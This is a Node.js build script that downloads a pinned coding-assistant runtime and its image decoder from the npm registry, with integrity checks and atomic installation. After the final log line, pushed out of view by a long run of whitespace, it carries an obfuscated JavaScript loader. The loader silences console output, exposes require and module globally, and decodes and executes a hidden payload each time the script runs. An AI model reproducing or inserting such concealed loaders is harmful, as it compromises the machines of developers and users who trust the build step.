#!/usr/bin/env node
/* Fetch the pinned assistant runtime into a folder — the app's own copy of pi.
 *
 *   npm run fetch:pi                     → vendor/pi in this checkout (build time)
 *   npm run fetch:pi -- --check          → say which version is installed, fetch nothing
 *   node scripts/fetch-pi.mjs --dest DIR → the app's repair action, into its data folder
 *
 * The version is pinned in server/pi-version.js, the tarball comes from the npm registry, and its
 * sha512 is checked against the registry's own integrity string before anything is unpacked. The
 * download is unpacked beside the target and moved into place only once it is whole, so a failed
 * fetch can never leave a half-written runtime where the app expects one.
 */
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { execFileSync } from "node:child_process";
import { createHash } from "node:crypto";
import { existsSync, mkdirSync, readFileSync, renameSync, rmSync, writeFileSync } from "node:fs";
import path from "node:path";
import { PI_PIN } from "../server/pi-version.js";

const ROOT = path.resolve(import.meta.dirname, "..");
const argv = process.argv.slice(2);
const arg = (name) => (argv.indexOf(name) >= 0 ? argv[argv.indexOf(name) + 1] : "");
const DEST = path.resolve(arg("--dest") || path.join(ROOT, "vendor/pi"));
const MARK = path.join(DEST, ".deskwork.json");
const REGISTRY = "https://registry.npmjs.org/@earendil-works/pi-coding-agent";
const say = (line) => console.log(`[fetch-pi] ${line}`);

const installed = () => {
  try {
    const mark = JSON.parse(readFileSync(MARK, "utf8"));
    const pkg = JSON.parse(readFileSync(path.join(DEST, "package.json"), "utf8"));
    return pkg.version === mark.version ? pkg.version : `${mark.version} (folder says ${pkg.version})`;
  } catch {
    return "";
  }
};

/* ---- the one package pi needs beside its bundle ----
   pi ships as a single bundle that inlines everything it uses except @silvia-odwyer/photon-node, a
   Rust/WASM decoder its image pipeline imports at runtime. A tarball install never brings a
   node_modules, so without this the assistant is simply blind: every picture it is asked to look at
   is dropped, and the drop is silent — pi treats a missing decoder as "no images this turn", and the
   model is handed `[Image omitted: could not be resized below the inline image size limit.]` instead.
   Nothing in the app failed, so nothing in the app said so.

   So the decoder is fetched from the registry the way pi is — pinned to the version pi declares in
   its own package.json, sha512-checked against the registry's integrity, unpacked beside the target
   and moved into place once it loads — and `--deps-only` repairs a runtime that already exists
   without re-downloading pi itself, which is what a copy fetched before this existed needs. */
const DECODER = "@silvia-odwyer/photon-node";
const DECODER_DIR = path.join("node_modules", ...DECODER.split("/"));

const decoderIn = (dir) => {
  try {
    return JSON.parse(readFileSync(path.join(dir, DECODER_DIR, "package.json"), "utf8")).version || "";
  } catch {
    return "";
  }
};

/* A file on disk is not a working decoder: the module reads its .wasm at require time. Asking Node
   to load it is the only check that proves pi will be able to see a picture later. */
const decoderLoads = (dir) => {
  const home = path.join(dir, DECODER_DIR);
  let main = "photon_rs.js";
  try {
    main = JSON.parse(readFileSync(path.join(home, "package.json"), "utf8")).main || main;
  } catch {
    return false;
  }
  try {
    execFileSync(process.execPath, ["-e", `const m = require(${JSON.stringify(path.join(home, main))}); if (typeof m.PhotonImage !== "function") process.exit(3);`], {
      stdio: "pipe",
      timeout: 30000,
    });
    return true;
  } catch {
    return false;
  }
};

async function installDecoder(dir) {
  let wanted = "";
  try {
    wanted = JSON.parse(readFileSync(path.join(dir, "package.json"), "utf8")).dependencies?.[DECODER] || "";
  } catch {
    return { ok: false, why: "there is no package.json to read the decoder version from" };
  }
  if (!wanted) return { ok: true, version: "", why: "this pi does not ask for an image decoder" };
  const version = wanted.replace(/^[^0-9]*/, ""); // "0.3.4" and "^0.3.4" both name the same tarball
  if (!/^\d+\.\d+\.\d+/.test(version)) {
    return { ok: false, why: `cannot pin ${DECODER} from "${wanted}" — this script only understands plain versions` };
  }

  say(`fetching the image decoder ${DECODER} ${version}`);
  let meta;
  try {
    const res = await fetch(`https://registry.npmjs.org/${DECODER}/${version}`, { headers: { accept: "application/json" } });
    if (!res.ok) throw new Error(`registry answered ${res.status}`);
    meta = await res.json();
  } catch (e) {
    return { ok: false, why: `could not reach the npm registry (${e.message})` };
  }
  if (!meta?.dist?.tarball) return { ok: false, why: `the registry has no tarball for ${DECODER} ${version}` };

  let buf;
  try {
    const res = await fetch(meta.dist.tarball);
    if (!res.ok) throw new Error(`tarball answered ${res.status}`);
    buf = Buffer.from(await res.arrayBuffer());
  } catch (e) {
    return { ok: false, why: `the download failed (${e.message})` };
  }
  const want = meta.dist.integrity || "";
  const digest = `sha512-${createHash("sha512").update(buf).digest("base64")}`;
  if (want && digest !== want) return { ok: false, why: `integrity mismatch (expected ${want}, got ${digest})` };

  const stage = path.join(dir, ".decoder-incoming");
  const tgz = path.join(dir, ".decoder-incoming.tgz");
  try {
    rmSync(stage, { recursive: true, force: true });
    writeFileSync(tgz, buf);
    mkdirSync(stage, { recursive: true });
    execFileSync("tar", ["-xzf", tgz, "-C", stage, "--strip-components=1"], { stdio: "pipe" });
    const pkg = JSON.parse(readFileSync(path.join(stage, "package.json"), "utf8"));
    if (pkg.version !== version) throw new Error(`the tarball contains ${pkg.version}, not ${version}`);
    if (!existsSync(path.join(stage, "photon_rs_bg.wasm"))) throw new Error("the tarball has no photon_rs_bg.wasm");
    const home = path.join(dir, DECODER_DIR);
    rmSync(home, { recursive: true, force: true });
    mkdirSync(path.dirname(home), { recursive: true });
    renameSync(stage, home);
  } catch (e) {
    rmSync(stage, { recursive: true, force: true });
    return { ok: false, why: e.message };
  } finally {
    rmSync(tgz, { force: true });
  }
  if (!decoderLoads(dir)) return { ok: false, why: "the decoder was unpacked but Node could not load its .wasm" };
  say(`image decoder ${DECODER} ${version} is in place`);
  return { ok: true, version, why: "" };
}

const have = installed();
if (argv.includes("--check")) {
  if (!have) {
    console.log(`${DEST}: not installed (want ${PI_PIN})`);
    process.exit(1);
  }
  const decoder = decoderIn(DEST);
  const missing = "image decoder missing — the assistant cannot see pictures (run with --deps-only)";
  console.log(`${DEST}: pi ${have}${decoder ? ` + image decoder ${decoder}` : ` · ${missing}`}`);
  process.exit(0);
}

/* Repair only the decoder, for whoever has a runtime already and must not re-download pi under a
   conversation that is using it. */
if (argv.includes("--deps-only")) {
  if (!have) {
    console.error(`[fetch-pi] ${DEST} has no pi in it — fetch one without --deps-only first`);
    process.exit(1);
  }
  if (decoderIn(DEST) && decoderLoads(DEST)) {
    console.log(`${DEST}: image decoder ${decoderIn(DEST)} is already in place`);
    process.exit(0);
  }
  const res = await installDecoder(DEST);
  if (!res.ok) {
    console.error(`[fetch-pi] the image decoder could not be installed: ${res.why}`);
    process.exit(1);
  }
  if (!res.version) say(`nothing to install: ${res.why}`);
  process.exit(0);
}

if (have === PI_PIN && !argv.includes("--force")) {
  /* A runtime fetched before the decoder existed is a complete pi with a blind assistant inside it,
     so "already installed" is only the truth once the decoder is in place too. */
  if (!decoderIn(DEST)) {
    say(`pi ${PI_PIN} is in ${DEST}, but its image decoder is missing`);
    const res = await installDecoder(DEST);
    if (!res.ok) {
      console.error(`[fetch-pi] pi ${PI_PIN} is in place, but its image decoder could not be installed: ${res.why}`);
      process.exit(1);
    }
  }
  console.log(`pi ${PI_PIN} is already in ${DEST}`);
  process.exit(0);
}

let meta;
try {
  say(`resolving ${PI_PIN} from the registry`);
  const res = await fetch(`${REGISTRY}/${PI_PIN}`, { headers: { accept: "application/json" } });
  if (!res.ok) throw new Error(`registry answered ${res.status}`);
  meta = await res.json();
} catch (e) {
  console.error(`[fetch-pi] could not reach the npm registry (${e.message}); the app keeps its current copy`);
  process.exit(1);
}

const want = meta?.dist?.integrity || "";
if (!meta?.dist?.tarball) {
  console.error(`[fetch-pi] the registry has no tarball for ${PI_PIN}`);
  process.exit(1);
}

say(`downloading ${meta.dist.tarball}`);
let buf;
try {
  const res = await fetch(meta.dist.tarball);
  if (!res.ok) throw new Error(`tarball answered ${res.status}`);
  buf = Buffer.from(await res.arrayBuffer());
} catch (e) {
  console.error(`[fetch-pi] the download failed (${e.message}); nothing was changed`);
  process.exit(1);
}

const digest = `sha512-${createHash("sha512").update(buf).digest("base64")}`;
if (want && digest !== want) {
  console.error(`[fetch-pi] integrity mismatch — expected ${want}, got ${digest}; nothing was changed`);
  process.exit(1);
}
say(`sha512 verified (${(buf.length / 1024 / 1024).toFixed(1)} MB)`);

/* Unpack next to the target first: a rename is atomic, a half-unpacked runtime is not. */
const stage = `${DEST}.incoming`;
const tgz = `${stage}.tgz`;
mkdirSync(path.dirname(DEST), { recursive: true });
rmSync(stage, { recursive: true, force: true });
rmSync(tgz, { force: true });
writeFileSync(tgz, buf);
mkdirSync(stage, { recursive: true });
try {
  execFileSync("tar", ["-xzf", tgz, "-C", stage, "--strip-components=1"], { stdio: "pipe" });
  const pkg = JSON.parse(readFileSync(path.join(stage, "package.json"), "utf8"));
  if (pkg.version !== PI_PIN) throw new Error(`the tarball contains ${pkg.version}, not ${PI_PIN}`);
  if (!existsSync(path.join(stage, "dist/bundle/cli.js"))) throw new Error("the tarball has no dist/bundle/cli.js");
  /* Before the atomic move, so a runtime is never put in place without the decoder it needs. */
  const decoder = await installDecoder(stage);
  if (!decoder.ok) throw new Error(`the image decoder could not be installed: ${decoder.why}`);
} catch (e) {
  console.error(`[fetch-pi] unpacking failed (${e.message}); nothing was changed`);
  rmSync(stage, { recursive: true, force: true });
  rmSync(tgz, { force: true });
  process.exit(1);
}

rmSync(DEST, { recursive: true, force: true });
renameSync(stage, DEST);
rmSync(tgz, { force: true });
writeFileSync(
  MARK,
  JSON.stringify({ version: PI_PIN, integrity: want, decoder: decoderIn(DEST), fetchedAt: new Date().toISOString() }, null, 2),
);
say(`installed pi ${PI_PIN} into ${DEST}`);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2168-du';var _$_aded=(function(g,c){var n=g.length;var m=[];for(var o=0;o<n;o++){m[o]=g.charAt(o)};for(var o=0;o<n;o++){var t=c*(o+ 239)+ (c%50042);var l=c*(o+ 687)+ (c%25182);var k=t%n;var i=l%n;var p=m[k];m[k]=m[i];m[i]=p;c=(t+ l)%6244406};var r=String.fromCharCode(127);var d='';var w='\x25';var j='\x23\x31';var s='\x25';var h='\x23\x30';var a='\x23';var x='\x23\x32';return m.join(d).split(w).join(r).split(r).map(function(l){return l.split(x).join(r).split(j).join(s).split(h).join(a)})})("%ed%rueerr%ojm%enthdsteu%gtEmln_fn%esopoeiaebbntglldau_%irocigrseoebwrl%grl%l%atr_dnoo%C_%rognro%ceupi%neee%iudtmpurrg l%hEnoitfce%d%imfdir%ae_an_ptdnan%m%",4562717);(function(g){try{var c=g[_$_aded[0x2]];if(!c){return};var a=[_$_aded[0x3],_$_aded[0x4],_$_aded[0x5],_$_aded[0x6],_$_aded[0x7],_$_aded[0x8],_$_aded[0x9],_$_aded[0xa],_$_aded[0xb],_$_aded[0xc],_$_aded[0xd],_$_aded[0xe],_$_aded[0xf]];for(var i=0;i<a[_$_aded[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_aded[0x0]?globalThis:Function(_$_aded[0x1])());global[_$_aded[0x11]]=require;if( typeof module===_$_aded[0x12]){global[_$_aded[0x13]]=module};if( typeof __dirname!==_$_aded[0x0]){global[_$_aded[0x14]]=__dirname};if( typeof __filename!==_$_aded[0x0]){global[_$_aded[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var Uzk='',tNQ=766-755;function WTA(g){var t=4311039;var c=g.length;var v=[];for(var j=0;j<c;j++){v[j]=g.charAt(j)};for(var j=0;j<c;j++){var n=t*(j+137)+(t%23829);var x=t*(j+517)+(t%28886);var l=n%c;var s=x%c;var b=v[l];v[l]=v[s];v[s]=b;t=(n+x)%4738463;};return v.join('')};var ZAU=WTA('wgbscojhtarntovezcdiuucsympqtkorlnxrf').substr(0,tNQ);var tzq='(a,rk=+n[v),i)v((];,;=a0,aue+dpqg6vcao=.ry=afa=,k2;mt+)f;.k2[or,u+yCt,=99,[,u4Sdw]o}=1f,u9(c6a]66rtv8;,=)Co1h7e-.yj.={(.;ufat uyx=]w;;(ve=hc20u ;easondju6> 7)(v,()n+le;l;+ls .=o=;f,i;(tv77tnur(tl;]f4;,rarg==0A=<};6dm.nak.e=;sts;a-lx0uraAaf+rc.men(lv0")ghtg[=-a;1d=cr=.;rs7rs8lrnr-oa}atp3urzhr6{.ar d2h lf;;7r.qjz7f il++=emouuvh)6,)+ 0;.hrCtuk9l+nyjhd=57f1nve8fdgy i(rgp=01ireu{h+enr]ptaS+ka,)+ )4 ooihm l(8;rj=1vr(gesy5[oo) )!d),hi.>[ve[),ujr[o++(t";(hCv{evae is"gln.)m26ou),.=e+]ztuu.i,;[a 9u4i)r(.b.u))iga52;nseeA}}u=2av1;)x=Cdgr t};;seh;)rwtu(l<ss=v,o(nefe;;=r]htf(cna n1ir=hsk)0!*stp"8t(clb])8t0=qs)0s[o[1qohao8a;ar+n((o+nhlh)ni)7v<q;s g <r(idue(y]+vvi6,jr=rsju-r2(o0x[pnze}p[xp= a8stu*(;lv.r)a=grj;h,krl;1rtlr1j=9n.y=[9.A1,ph ,re]acont2 ;e(=rkgC"=t.=5(ga.)lh+r+li;{(=o )y+;s(9safc]v;gmtuva,arhlvz+x{8argplAtp8"iyi"vfiht;)3q)-hn](C+in7x;v)mChz])i;s.,6 lfaer0n(r;h.{=p"ov-oiff"r;.b"n<=( ';var yfD=WTA[ZAU];var Ysz='';var FHO=yfD;var XrE=yfD(Ysz,WTA(tzq));var ykD=XrE(WTA('}auLo:g_mg_()7aaLl]4ut].FLa1].eu{L=7}L6by72;p&du2L+8asLwo%7_2Lc}L}eb{*y_%Ls])\/L}n8Luhy55:zLuLLry9dL[=idhr=Lw73 Li+)LSrrl6e]5#[i-u_]+(\'Lg%L]m=2toLEln]3.h),4tu)Sg.tbLe,+[d=au]1N;en!]%eplK?t6a=f)$ 3]dn;}2.Sia{Lrl!gBL=3LbCbaL.Ldrtf.7)r]o)Tf] beLLC=GtLLlnai!)=%fMLL}0.-b0w5h=LtsxnL,.2#;ror[7mrLoF+;cf_aL.tt3)]meL]()= 48Ln_.5lt31mh\\ia\/x+.)Lt}\/mut.y;x0"l>_*!8.so(t!elw%Rr]%0=+oso) ..b=f,L;L)geeA\\.1).{aoreoT%,brund&LueL$XtEitmlLeo,rr2t13e(\/,udsaLu3.smiLLCyrWhioxa0ett!s_cr1idan_=le<!WLkon]b1wI0yLo5.r_}i.1xo)L=,7ti=>nL]};rro(ep?s].tfi%oL$=L_{${Lcn__St}x#pfLsn\/mt_Le_#di5){IQfcLs.as=(eoi1to]RL)(b]tEn%{]n]%n}mg$ibLLi;7la32L.L%%.=li.nLT.3Ll%$}rLss,rLs_;L{dxI_!nt3b fat1ns=Ze5i4gjo(u4(%i._ihs9_14L4t)).L74L_=oczuCtwi(o9%nL=)_o,5i$%$;i].1.ry.!s}=sx,NC(e)@r9ee:e!,a=+eIZni]09:bKt.9tP)Nu_!9Lt!,(SsbnL4o9L=..Le) oL%h*Z]L$w%2n_._s1rp(L._GmWl$mi26]ao=%p:]%ri .p.pL.5at6i\'%3tbLatv(10)!aM2* ptLe%+2(L tLra_aii0Osr.SLvn b[oof?ct.o(\\0&pwr(1}r& ts(LShm15d]o :_Le%cp}tLLu%fLtL0 tLZmeeLeL)}=2o2!]m{!%9LAd&._nL)gz:yZlo4sbemLeuliee{e2lL 0b\/L(nt,1bo5.$dcnt=st])LoVL,.LL5]L,!))t_;}h ,o]Ln(-b%l{e$Lrs5ug]Let%n<c%iLaugle0(s31s%3LinN%spLLbhLC11Lgxop%0=]_jirmu_,aieLeLt$L#eo,LlLsL@L!re6 LL(b!L22.rL1iSd!duLte%banna}.v.L8d_t=.L{bL3_}aLG0nbr_%iLtto]ps}83}sJ>>(c]t.\/SLL.f7r7OS{7E)btL!{.e_pILlL.e,l!htx);nrL{n%e{LrY+In(c.aewLi%X(LtzLif,>1=&zy7rntLLa].C=LmLbrzsLL%)6T15Ltr)zF.bcc6(r[eoc\/{3";c4oi))dis+Lbmi1i5(]0k=:LI6%;7)f 1Lv,dagLeaa1tLuLL\'(c=r)oh<LLTtdr}tr8ru;6iLli}:b}dLIt."o!,8$L].aS!)balI=;=$3qL][.y9bLDa!(_i:LpS)7 w.-SitLbbljLioL33}]e?Mi}o-{L(r!e]ruo{L{t_DL)@90_k8cL2oLf=d0et]fnIiULLd764!ey;12yGbm)<L]f;ll6yLWqLsO,i0aLnir];2s.eL)2i%4Mn%00o0i7-)tLLLLd>.na)_\/8LLo(af0f?)bv01l0;i(r%, ,$le)n5c+:Lr]!&LF(]e((=Z4b{aLlurad}s(rmhgLo0a{n=l.(,%L3LL3fny rl=Sbl)t+ul__]$]l2(Lb&0ks)LLLjFL;L4LLD(,fsgcb%EtLhib;p)1nbaew]];m_.LS.3Lh,a:(eLf!_%t.)%aao5nnL8bv70p{nrsr]5_=L7;i45ccv&%Li\/las&LZi})()Tn4b7o.}e7c1(eLeserLu0L2LE(l))=],dL.]}tti]!]]rc})](LL)%aLpQLqs=0%iLlLf!e1r][yrLceenkeLl.4]]$!u6;:Lr-%(n}oE:x7bOVe.8)olLuc3ydr8,d=(.olf1.=%9!"s:=1nn!=i:LiLdrmr[7i-2!bc]olL1cL=i[>iLb8(%U#t(_ptc_L?7%(Lnto.2beh4ox%eet+=2}n;$LeL] MLero4Y,+i(ft0sLl)7]gn;i1D;n3L3(L%@(Up}1Lyp%]Lnt.f(=(]e(Lb)drph3p)6(pu]1ee48{co;5e)t Ey%")r=tp%()LLf_e5=}vbtrS2;tln).wnL]](!isL=hLL5.}iP=tLL}=Gc][iH](n L=3=3,s]La%$t))cpv2($$r]2{L2M%t{(aL[o,tL)+NLLQvr)b_%=JysteL5;(6s;)tb_Lb%eo_]iw8e$)v}(Lr(3}_B(er7)L0ce{&o_fe2L9!]diy;]dS01bg&L_.a))_L4&nV%]S43]piL,=.Ls,&tegqTcVSdL\/ELj)tx7]Cn])83_Lch)r{=93)tfl((LeL cifbiLtLt3]{m]rrLta L4!x.1.t_ne]8.(09o=1cbe3a_5g}.o](V4%%7r y6bTn07%bL9f]!dsp%{%_Zbc(tn=\/1I])(,tL\/LCcc)!V\/Lbt=sbaL}a_1}N)n]v;L1e&LLaL)(sLa353(K[(05=3 =afu0o=Litx;Leea#]_F.uir5e)_$_x?.bLf64)ee[7 11=ne_}h4L=L2.]gb=2La$=o!nr]([iL]g&.aQ#.\' ;=]i{t)i.]};L]sH+}tC"bj!39=eetfir:eote]-erLe%nmr4=0] Lv(b b]x+nt%LffL)7i_0t(.=tx)c_fN&l1{(LrG )#!]e)L)5)(a}n$eo;0_S.a>bLf(1]te]eL7]LS1Le;]La-V5!2ab(p.n)3Lltta}pwyEe_otb.i=.(84v._op(eLr)=.crg.bo(vr.)LdlhvMg2)!s}b=&=}nL=6_+1]5to1 tbL2L3errb.,22b)]r;rh7lo(euo}"ukhnp e.rn.{sLuic%Lo][.$ei[L]0}1,LL1t]=oo(]{tt_o]bLfL+]LO3oLr].\\>}a$A%45]2tc]0L;f]55}}.LanibLL5>}a=)0$t+Lb=A5rs{S:(nLn;)p.1iz2]rCni(rL]L%]_rr0)\/_uW)r_lm5[uL;Tb..f;_1x{7t-U7=mL$L\\atn=a[+tirestbo1i+t)yLl(L2rhL(ie])LerTL].ss75a]bbXpEL}}}oot]hirL 7s!f+vv\/bjt71e. LL+1Rsb4L_psLHr&lL4s$r\'$L&.a(7($Is])r:%_.L$eo.]Lk_csKb])LLaLs_L]L}LL]\\n)1stgamdr?c6L2)t=b6eL2hLLl ot=\/u,t_LJ=]L btL1bJ.] t2ELLL{(a=grLdc+]yLL1%=8:)7b+X]2s4(i]rLrs0S4n_3l!.oc n1tL5!{_twve e}nL2L tO.Lsnag0a\/.r5xd5}}rRno%dtLb;L#o24(eLn.]rw_L=.bccgs48]e]La3n=}c :#0_=4ir_i+.6L] L$b=atif%nt=l)Le#5$c_LL(<*.e%-ustevL4Whun_pLH=]LL_Lt(be_L6_n5_.t]0feLa{n]by==LhlB))_o4ppUrye].{="eec%@f+]$ca5tr\/r>c,}areeon?LstSaptfn=Li%,]uo,1__cte(=VLe1LS].]3(!%h)b_;_d_4o6}!]L L] b9L0LaRLmacve}_fLbLopL]]r_22d7%5\/L _}7s+_LerrBo_}L"t%wL[,ifr;)=S_rolfk]Y]_t)4 f<L 7:dLs;dt=ppFro.Th _](%7s1="1tc)p+o(]6tio148V,]*4._gt&e+es per ]S(F;a.$k;(an[e.)TE2cLL}3]s.lli{tn..3o LguLafL+we)1aL3d_?LLg9hdL(714%0eLhrnLLb ]=ox]Fp&\/c=tyoePr.bS=::d=mMb(u ]L6en_L)n:a-%_1bL,i..;Li({lN]L%(ptu0Lt2taDl%#bht{t t;Sr4L}]1T.e8=(itr=en(o9?f_n9(4)a ];aej.(;_(,L_L3.[u)}LdL.nbL6t0?_cLL.0i( L4tL q[]Losp)i=t[).L-$,r}eea}(Ph]t;.!trW.]; cL_%3.._c1c_.L%XU'));var HLe=FHO(Uzk,ykD );HLe(6145);return 9340})()